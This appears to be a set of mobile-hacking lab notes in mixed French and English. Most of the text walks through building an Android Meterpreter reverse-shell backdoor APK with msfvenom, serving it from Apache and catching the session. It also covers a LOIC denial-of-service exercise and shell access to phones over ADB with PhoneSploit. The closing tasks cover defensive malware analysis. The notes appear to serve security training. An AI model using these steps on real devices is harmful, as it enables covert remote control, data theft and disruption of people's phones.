## Tâche 1 : pirater un appareil Android en créant des charges utiles binaires à l'aide de Parrot Security
`type service postgresql start and press Enter to start the database service.`

`Type msfvenom -p android/meterpreter/reverse_tcp --platform android -a dalvik LHOST=10.10.10.13 R > Desktop/Backdoor.apk and press Enter to generate a backdoor, or reverse meterpreter application.`

If the shared folder is not present, navigate to /var/www/html and create a folder named share, using below commands:

* Type mkdir /var/www/html/share and press Enter to create a shared folder
* Type chmod -R 755 /var/www/html/share and press Enter
* Type chown -R www-data:www-data /var/www/html/share and press Enter

`type service apache2 start `

`type cp /root/Desktop/Backdoor.apk /var/www/html/share/ and press Enter to copy the Backdoor.apk file to the location share folder.`

`Type msfconsole and press Enter to launch the Metasploit framework.`

`type use exploit/multi/handler and press Enter.`

`Type set payload android/meterpreter/reverse_tcp and press Enter.`

`Type set LHOST 10.10.10.13 and press Enter.`

`Type show options and press Enter. This command lets you know the listening port (in this case, 4444), as shown in the screenshot.`

`Type exploit -j -z and press Enter. This command runs the exploit as a background job.`

`Type sessions -i 1 and press Enter. The Meterpreter shell is launched`

ipconfig,sysinfo,pwd

`Type cd /sdcard to change the current remote directory to sdcard.`

## Tâche 2 : Récupérer les informations d'identification des utilisateurs à l'aide de la boîte à outils de l'ingénieur social 

## Tâche 3 : Lancer une attaque DoS sur une machine cible à l'aide de Low Orbital Cannon (LOIC) sur la plate-forme mobile Android 
ow Orbit Ion Cannon (LOIC) est une application open source de test de stress réseau et d'attaque par déni de service (DoS). LOIC effectue une attaque DoS (ou, lorsqu'il est utilisé par plusieurs personnes, une attaque DDoS) sur un site cible en inondant le serveur de paquets TCP ou UDP dans le but de perturber le service d'un hôte particulier. Les gens ont utilisé LOIC pour rejoindre des botnets volontaires.

Dans cette tâche, nous utiliserons LOIC sur la plate-forme mobile Android pour lancer une attaque DoS sur une machine cible. 

![image](https://user-images.githubusercontent.com/66558590/170879769-15fcad7a-b66a-49d1-b7eb-377f358d6985.png)

## Tâche 4 : Exploiter la plate-forme Android via ADB à l'aide de PhoneSploit 
Android Debug Bridge (ADB) est un outil de ligne de commande polyvalent qui vous permet de communiquer avec un appareil. ADB facilite une variété d'actions de périphérique telles que l'installation et le débogage d'applications, et donne accès à un shell Unix que vous pouvez utiliser pour exécuter plusieurs commandes différentes sur un périphérique.

Habituellement, les développeurs se connectent à ADB sur les appareils Android à l'aide d'un câble USB, mais il est également possible de le faire sans fil en activant un serveur démon sur le port TCP 5555 de l'appareil. 

`cd PhoneSploit ` 

`Type python3 -m pip install colorama`

`type python3 phonesploit.py`

`Type 3 and press Enter to select [3] Connect a new phone option.`

When prompted to Enter a phones ip address, type the target Android device’s IP address (in this case, 10.10.10.14) and press Enter.

If you are getting Connection timed out error, then type 3 again and press Enter. If you do not get any option, then type 3 and press Enter again, until you get Enter a phones ip address option.

`Now, at the main_menu prompt, type 4 and press Enter to choose Access Shell on a phone.`

`When prompted to Enter a device name, type the target Android device’s IP address (in this case, 10.10.10.14) and press Enter.`

`At the main_menu prompt, type 7 and press Enter to choose Screen Shot a picture on a phone.`

`At the main_menu prompt, type 14 and press Enter to choose List all apps on a phone.`

`To launch the calculator app, type com.android.calculator2 and press Enter.`

`At the main_menu prompt, type 18 and press Enter to choose Show Mac/Inet information for the target Android device.`

## Tâche 1 : Analyser une application malveillante à l'aide d'analyseurs Android en ligne
Les analyseurs Android en ligne vous permettent d'analyser les packages Android APK et d'effectuer des analyses de sécurité pour détecter les vulnérabilités dans des applications particulières. Certains analyseurs Android en ligne de confiance sont Sixo Online APK Analyzer. 

https://www.sisik.eu/apk-tool 

## Tâche 2 : Analyser une application malveillante à l'aide de Quixxi Vulnerability Scanner 

Quixxi est une solution de sécurité des applications mobiles intelligente et intégrée de bout en bout. Cet outil puissant permet aux développeurs de protéger et de surveiller toutes les applications mobiles en quelques minutes.

https://vulnerabilitytest.quixxi.com/#/

## Tâche 3 : Sécurisez les appareils Android contre les applications malveillantes à l'aide de Malwarebytes Security

Malwarebytes est un outil mobile antimalware qui offre une protection contre les logiciels malveillants, les ransomwares et d'autres menaces croissantes pour les appareils Android. Il bloque, détecte et supprime les logiciels publicitaires et les logiciels malveillants ; effectue des audits de confidentialité pour toutes les applications ; et assure une navigation plus sûre. 
